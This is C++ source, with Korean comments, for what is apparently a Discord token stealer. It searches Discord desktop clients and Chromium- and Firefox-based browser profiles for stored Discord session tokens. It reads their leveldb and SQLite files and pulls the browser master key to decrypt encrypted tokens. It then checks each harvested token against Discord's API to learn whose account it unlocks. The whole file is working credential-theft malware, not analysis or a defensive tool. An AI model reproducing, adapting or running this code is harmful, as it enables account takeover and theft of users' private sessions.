#include "dtok.hpp"

#include <windows.h>
#include <shlobj.h>

#include <algorithm>
#include <cstdint>
#include <optional>
#include <string>
#include <string_view>
#include <utility>
#include <vector>

#include "config.hpp"
#include "http.hpp"
#include "json.hpp"
#include "leveldb.hpp"
#include "os_crypt.hpp"
#include "strutil.hpp"

namespace dtok {

namespace {

constexpr std::string_view kMagic = "dQw4w9WgXcQ:";
constexpr std::string_view kTokenSuffix = std::string_view("\x01token", 6);

bool b64url(char c) {
    return (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') ||
           c == '-' || c == '_';
}

bool b64any(char c) { return b64url(c) || c == '+' || c == '/' || c == '='; }

bool looks_like_token(std::string_view s) {
    if (s.size() < 50 || s.size() > 130) return false;

    if (s.rfind("mfa.", 0) == 0) {
        const std::string_view rest = s.substr(4);
        if (rest.size() < 70 || rest.size() > 110) return false;
        for (char c : rest) if (!b64url(c)) return false;
        return true;
    }

    const auto d1 = s.find('.');
    if (d1 == std::string_view::npos) return false;
    const auto d2 = s.find('.', d1 + 1);
    if (d2 == std::string_view::npos) return false;
    if (s.find('.', d2 + 1) != std::string_view::npos) return false;

    const std::string_view a = s.substr(0, d1);
    const std::string_view b = s.substr(d1 + 1, d2 - d1 - 1);
    const std::string_view c = s.substr(d2 + 1);

    if (a.size() < 23 || a.size() > 27) return false;
    if (b.size() < 6 || b.size() > 7) return false;
    if (c.size() < 25 || c.size() > 45) return false;

    for (char ch : a) if (!b64url(ch)) return false;
    for (char ch : b) if (!b64url(ch)) return false;
    for (char ch : c) if (!b64url(ch)) return false;

    // 첫 분절은 base64 로 인코딩된 snowflake(십진 문자열)다. 이게 가장 강한 판별이다.
    const auto raw = su::b64url_decode(a);
    if (raw.size() < 17 || raw.size() > 20) return false;
    for (uint8_t v : raw) if (v < '0' || v > '9') return false;
    return true;
}

std::wstring known_folder(REFKNOWNFOLDERID id) {
    PWSTR raw = nullptr;
    if (FAILED(SHGetKnownFolderPath(id, 0, nullptr, &raw))) return {};
    std::wstring out(raw);
    CoTaskMemFree(raw);
    return out;
}

bool dir_exists(const std::wstring& p) {
    const DWORD a = GetFileAttributesW(p.c_str());
    return a != INVALID_FILE_ATTRIBUTES && (a & FILE_ATTRIBUTE_DIRECTORY);
}

bool file_exists(const std::wstring& p) {
    const DWORD a = GetFileAttributesW(p.c_str());
    return a != INVALID_FILE_ATTRIBUTES && !(a & FILE_ATTRIBUTE_DIRECTORY);
}

// leveldb 는 이진이라 scan 쪽 normalize_encoding 을 쓰면 안 된다. 그대로 읽는다.
bool read_raw(const std::wstring& path, std::string& out, uint64_t& mtime, size_t cap) {
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ,
                           FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                           nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;

    LARGE_INTEGER size{};
    FILETIME ft{};
    if (!GetFileSizeEx(h, &size) || !GetFileTime(h, nullptr, nullptr, &ft)) {
        CloseHandle(h);
        return false;
    }
    if (size.QuadPart <= 0 || static_cast<uint64_t>(size.QuadPart) > cap) {
        CloseHandle(h);
        return false;
    }

    ULARGE_INTEGER u{};
    u.LowPart = ft.dwLowDateTime;
    u.HighPart = ft.dwHighDateTime;
    mtime = u.QuadPart;

    out.assign(static_cast<size_t>(size.QuadPart), '\0');
    DWORD got = 0;
    const BOOL ok = ReadFile(h, out.data(), static_cast<DWORD>(out.size()), &got, nullptr);
    CloseHandle(h);
    if (!ok) return false;

    out.resize(got);
    return !out.empty();
}

struct Store {
    std::wstring dir;
    std::wstring local_state;  // 비어 있으면 암호문 패스를 건너뛴다(평문 저장소).
    const char* label = "";
    bool sqlite = false;
};

void add_store(std::vector<Store>& out, std::wstring dir, std::wstring state, const char* label,
               bool sqlite) {
    if (dir.empty()) return;
    if (sqlite ? !file_exists(dir) : !dir_exists(dir)) return;

    const std::wstring key = su::lower(dir);
    for (const auto& s : out) if (su::lower(s.dir) == key) return;
    out.push_back(Store{std::move(dir), std::move(state), label, sqlite});
}

std::vector<Store> build_stores() {
    const std::wstring roaming = known_folder(FOLDERID_RoamingAppData);
    const std::wstring local = known_folder(FOLDERID_LocalAppData);

    std::vector<Store> stores;

    // 데스크톱 클라이언트. Local State 는 leveldb 폴더의 두 단계 위다.
    for (const char* name : {"discord", "discordcanary", "discordptb", "discord-development",
                             "Lightcord"}) {
        if (roaming.empty()) break;
        const std::wstring base = roaming + L"\\" + su::widen(name);
        add_store(stores, base + L"\\Local Storage\\leveldb", base + L"\\Local State", name, false);
    }

    // Chromium 계열. 프로필마다 leveldb 가 있고 Local State 는 User Data 바로 아래 하나뿐이다.
    struct Chromium { const wchar_t* tail; const char* label; };
    static const Chromium kChromium[] = {
        {L"\\Google\\Chrome\\User Data", "chrome"},
        {L"\\Google\\Chrome SxS\\User Data", "chrome-sxs"},
        {L"\\Chromium\\User Data", "chromium"},
        {L"\\Microsoft\\Edge\\User Data", "edge"},
        {L"\\BraveSoftware\\Brave-Browser\\User Data", "brave"},
        {L"\\Vivaldi\\User Data", "vivaldi"},
        {L"\\Yandex\\YandexBrowser\\User Data", "yandex"},
    };

    if (!local.empty()) {
        for (const auto& c : kChromium) {
            const std::wstring base = local + c.tail;
            if (!dir_exists(base)) continue;
            const std::wstring state = base + L"\\Local State";

            WIN32_FIND_DATAW fd{};
            HANDLE h = FindFirstFileW((base + L"\\*").c_str(), &fd);
            if (h == INVALID_HANDLE_VALUE) continue;
            do {
                if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
                const std::wstring nm = fd.cFileName;
                if (nm == L"." || nm == L"..") continue;
                add_store(stores, base + L"\\" + nm + L"\\Local Storage\\leveldb", state, c.label,
                          false);
            } while (FindNextFileW(h, &fd));
            FindClose(h);
        }
    }

    // Opera 계열은 Roaming 고정 경로.
    if (!roaming.empty()) {
        for (const wchar_t* name : {L"Opera Stable", L"Opera GX Stable"}) {
            const std::wstring base = roaming + L"\\Opera Software\\" + name;
            add_store(stores, base + L"\\Local Storage\\leveldb", base + L"\\Local State", "opera",
                      false);
        }
    }

    // Firefox 는 leveldb 가 아니라 SQLite 이고 값이 평문이다.
    if (!roaming.empty()) {
        const std::wstring ff = roaming + L"\\Mozilla\\Firefox\\Profiles";
        if (dir_exists(ff)) {
            WIN32_FIND_DATAW fd{};
            HANDLE h = FindFirstFileW((ff + L"\\*").c_str(), &fd);
            if (h != INVALID_HANDLE_VALUE) {
                do {
                    if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
                    const std::wstring nm = fd.cFileName;
                    if (nm == L"." || nm == L"..") continue;
                    add_store(stores,
                              ff + L"\\" + nm +
                                  L"\\storage\\default\\https+++discord.com\\ls\\data.sqlite",
                              L"", "firefox", true);
                } while (FindNextFileW(h, &fd));
                FindClose(h);
            }
        }
    }

    return stores;
}

// Local Storage 값은 타입 태그 1바이트 + 문자열이다. 0x00 은 UTF-16LE, 0x01 은 라틴1.
// 값이 JSON 문자열이면 따옴표를 벗긴다.
std::optional<std::string> value_text(const std::string& v) {
    if (v.empty()) return std::nullopt;

    std::string s;
    if (static_cast<uint8_t>(v[0]) == 0x00) {
        s.reserve(v.size() / 2);
        for (size_t i = 1; i + 1 < v.size(); i += 2) {
            const uint16_t u = static_cast<uint16_t>(static_cast<uint8_t>(v[i])) |
                               (static_cast<uint16_t>(static_cast<uint8_t>(v[i + 1])) << 8);
            if (u == 0) continue;
            s.push_back(u < 0x80 ? static_cast<char>(u) : '?');
        }
    } else if (static_cast<uint8_t>(v[0]) == 0x01) {
        s.assign(v, 1, std::string::npos);
    } else {
        return std::nullopt;
    }

    if (s.size() >= 2 && s.front() == '"' && s.back() == '"') s = s.substr(1, s.size() - 2);
    if (s.empty()) return std::nullopt;
    return s;
}

void push_token(const std::string& text, const std::vector<uint8_t>* key, const std::string& source,
                uint64_t mtime, std::vector<DCandidate>& out) {
    if (text.starts_with(kMagic)) {
        if (!key) return;
        const auto blob = su::b64url_decode(std::string_view(text).substr(kMagic.size()));
        if (auto plain = oscrypt::decrypt(blob, *key); plain && looks_like_token(*plain))
            out.push_back(DCandidate{*plain, source, mtime});
        return;
    }
    if (looks_like_token(text)) out.push_back(DCandidate{text, source, mtime});
}

// 키 지정 패스: leveldb 를 풀어 _<origin>\x00\x01token 키만 본다. 오탐이 거의 없다.
void structured_scan(const std::string& data, bool wal, const std::vector<uint8_t>* key,
                     const std::string& source, uint64_t mtime, std::vector<DCandidate>& out) {
    std::vector<leveldb::Record> records;
    const bool ok = wal ? leveldb::read_wal(data, records) : leveldb::read_table(data, records);
    if (!ok) return;

    for (const auto& r : leveldb::resolve_latest(std::move(records))) {
        if (r.deleted) continue;
        if (r.key.size() < 8 || r.key.front() != '_') continue;
        if (r.key.find("discord.com") == std::string::npos &&
            r.key.find("discordapp.com") == std::string::npos)
            continue;
        if (!std::string_view(r.key).ends_with(kTokenSuffix)) continue;

        if (const auto text = value_text(r.value)) push_token(*text, key, source, mtime, out);
    }
}

// 원시 패스: 압축 블록이나 예상 밖 구조까지 덮는다. 형식 검사와 API 확인이 오탐을 거른다.
void raw_scan(const std::string& data, const std::vector<uint8_t>* key, const std::string& source,
              uint64_t mtime, std::vector<DCandidate>& out) {
    if (key) {
        size_t i = 0;
        while ((i = data.find(kMagic.data(), i, kMagic.size())) != std::string::npos) {
            size_t j = i + kMagic.size();
            size_t k = j;
            while (k < data.size() && b64any(data[k])) ++k;
            if (k > j + 16) push_token(std::string(kMagic) + data.substr(j, k - j), key, source,
                                       mtime, out);
            i = k;
        }
    }

    // 평문 mfa 토큰
    size_t m = 0;
    while ((m = data.find("mfa.", m)) != std::string::npos) {
        size_t k = m + 4;
        while (k < data.size() && b64url(data[k])) ++k;
        const std::string_view cand(data.data() + m, k - m);
        if (looks_like_token(cand)) out.push_back(DCandidate{std::string(cand), source, mtime});
        m = k > m ? k : m + 1;
    }

    // 평문 일반 토큰. 앞 글자가 base64 면 단어 중간이므로 건너뛴다.
    for (size_t i = 0; i + 50 < data.size(); ++i) {
        if (!b64url(data[i])) continue;
        if (i > 0 && b64url(data[i - 1])) continue;

        size_t j = i;
        int dots = 0;
        while (j < data.size() && (b64url(data[j]) || data[j] == '.')) {
            if (data[j] == '.') ++dots;
            ++j;
        }
        if (dots == 2) {
            const std::string_view cand(data.data() + i, j - i);
            if (looks_like_token(cand)) out.push_back(DCandidate{std::string(cand), source, mtime});
        }
        i = j > i ? j - 1 : i;
    }
}

int retry_after_ms(const std::string& body) {
    js::Value v;
    if (!js::parse(body, v)) return 1500;
    if (const js::Value* r = v.find("retry_after"); r && r->type == js::Value::Type::Num) {
        const double ms = r->num * 1000.0;
        if (ms > 0 && ms < 30'000) return static_cast<int>(ms) + 250;
    }
    return 1500;
}

} // namespace

std::vector<DCandidate> collect(std::vector<StoreStat>* stats) {
    std::vector<DCandidate> out;
    const std::vector<Store> stores = build_stores();
    const ULONGLONG deadline = GetTickCount64() + cfg::kDScanBudgetMs;
    size_t total = 0;

    for (const auto& s : stores) {
        if (GetTickCount64() > deadline || total >= cfg::kMaxFilesTotal) break;

        const size_t before = out.size();
        size_t files = 0;

        if (s.sqlite) {
            std::string data;
            uint64_t mtime = 0;
            if (read_raw(s.dir, data, mtime, cfg::kMaxLeveldbBytes)) {
                ++files;
                ++total;
                raw_scan(data, nullptr, std::string(s.label) + ":" + su::narrow(s.dir), mtime, out);
            }
            if (stats) stats->push_back(StoreStat{s.dir, s.label, files, out.size() - before});
            continue;
        }

        const std::string label = std::string(s.label) + ":" + su::narrow(s.dir);
        std::optional<std::vector<uint8_t>> key;
        bool keyTried = false;

        WIN32_FIND_DATAW fd{};
        HANDLE h = FindFirstFileW((s.dir + L"\\*").c_str(), &fd);
        if (h == INVALID_HANDLE_VALUE) {
            if (stats) stats->push_back(StoreStat{s.dir, s.label, 0, 0});
            continue;
        }

        do {
            if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
            if (files >= static_cast<size_t>(cfg::kMaxDFilesPerStore)) break;
            if (GetTickCount64() > deadline) break;

            const std::wstring low = su::lower(fd.cFileName);
            if (!low.ends_with(L".ldb") && !low.ends_with(L".log") && !low.ends_with(L".sst"))
                continue;

            std::string data;
            uint64_t mtime = 0;
            if (!read_raw(s.dir + L"\\" + fd.cFileName, data, mtime, cfg::kMaxLeveldbBytes))
                continue;
            ++files;
            ++total;

            if (!keyTried) {
                keyTried = true;
                if (!s.local_state.empty()) key = oscrypt::master_key(s.local_state);
            }

            const std::string source = label + ":" + su::narrow(fd.cFileName);
            const std::vector<uint8_t>* kp = key ? &*key : nullptr;
            structured_scan(data, low.ends_with(L".log"), kp, source, mtime, out);
            raw_scan(data, kp, source, mtime, out);
        } while (FindNextFileW(h, &fd));
        FindClose(h);

        if (stats) stats->push_back(StoreStat{s.dir, s.label, files, out.size() - before});
    }

    return out;
}

std::optional<DUser> whoami(std::string_view token) {
    for (int attempt = 0; attempt < 3; ++attempt) {
        const auto r = http::request(L"GET", std::wstring(L"discord.com"),
                                     std::wstring(L"/api/v9/users/@me"),
                                     {{L"Authorization", su::widen(token)},
                                      {L"Accept", L"application/json"}},
                                     {});
        if (!r) return std::nullopt;
        if (r->status == 429) {
            Sleep(static_cast<DWORD>(retry_after_ms(r->body)));
            continue;
        }
        if (r->status != 200) return std::nullopt;

        js::Value v;
        if (!js::parse(r->body, v)) return std::nullopt;

        DUser u;
        if (const js::Value* id = v.find("id"); id && id->type == js::Value::Type::Str)
            u.id = id->str;
        if (u.id.empty()) return std::nullopt;

        if (const js::Value* g = v.find("global_name");
            g && g->type == js::Value::Type::Str && !g->str.empty())
            u.name = g->str;
        if (u.name.empty()) {
            if (const js::Value* n = v.find("username"); n && n->type == js::Value::Type::Str)
                u.name = n->str;
        }
        if (u.name.empty()) u.name = u.id;
        return u;
    }
    return std::nullopt;
}

std::wstring probe_report() {
    std::wstring out = L"== discord stores ==\r\n";
    const std::vector<Store> stores = build_stores();

    out += L"stores=" + std::to_wstring(stores.size()) + L"\r\n\r\n";
    if (stores.empty()) return out + L"(none found)\r\n";

    for (const auto& s : stores) {
        out += s.dir + L"  [" + su::widen(s.label) + L"]\r\n";

        if (!s.local_state.empty()) {
            out += file_exists(s.local_state) ? L"    local_state: present" : L"    local_state: missing";
            if (file_exists(s.local_state)) {
                const auto key = oscrypt::master_key(s.local_state);
                out += key ? L"  key: ok(" + std::to_wstring(key->size()) + L"B)"
                           : L"  key: FAILED";
            }
            out += L"\r\n";
        } else {
            out += L"    local_state: n/a (plaintext store)\r\n";
        }

        if (s.sqlite) {
            WIN32_FILE_ATTRIBUTE_DATA fa{};
            if (GetFileAttributesExW(s.dir.c_str(), GetFileExInfoStandard, &fa))
                out += std::wstring(L"    size=") +
                       std::to_wstring((static_cast<uint64_t>(fa.nFileSizeHigh) << 32) |
                                       fa.nFileSizeLow) + L"\r\n";
            continue;
        }

        WIN32_FIND_DATAW fd{};
        HANDLE h = FindFirstFileW((s.dir + L"\\*").c_str(), &fd);
        if (h == INVALID_HANDLE_VALUE) {
            out += L"    (unreadable)\r\n\r\n";
            continue;
        }

        int ldb = 0, log = 0, magic = 0;
        do {
            if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
            const std::wstring low = su::lower(fd.cFileName);
            if (low.ends_with(L".ldb") || low.ends_with(L".sst")) ++ldb;
            else if (low.ends_with(L".log")) ++log;
            else continue;

            std::string data;
            uint64_t mtime = 0;
            if (!read_raw(s.dir + L"\\" + fd.cFileName, data, mtime, cfg::kMaxLeveldbBytes))
                continue;
            if (data.find(kMagic) != std::string::npos) ++magic;
        } while (FindNextFileW(h, &fd));
        FindClose(h);

        out += L"    files: ldb=" + std::to_wstring(ldb) + L" log=" + std::to_wstring(log) +
               L" encrypted_blob=" + std::to_wstring(magic) + L"\r\n\r\n";
    }
    return out;
}

} // namespace dtok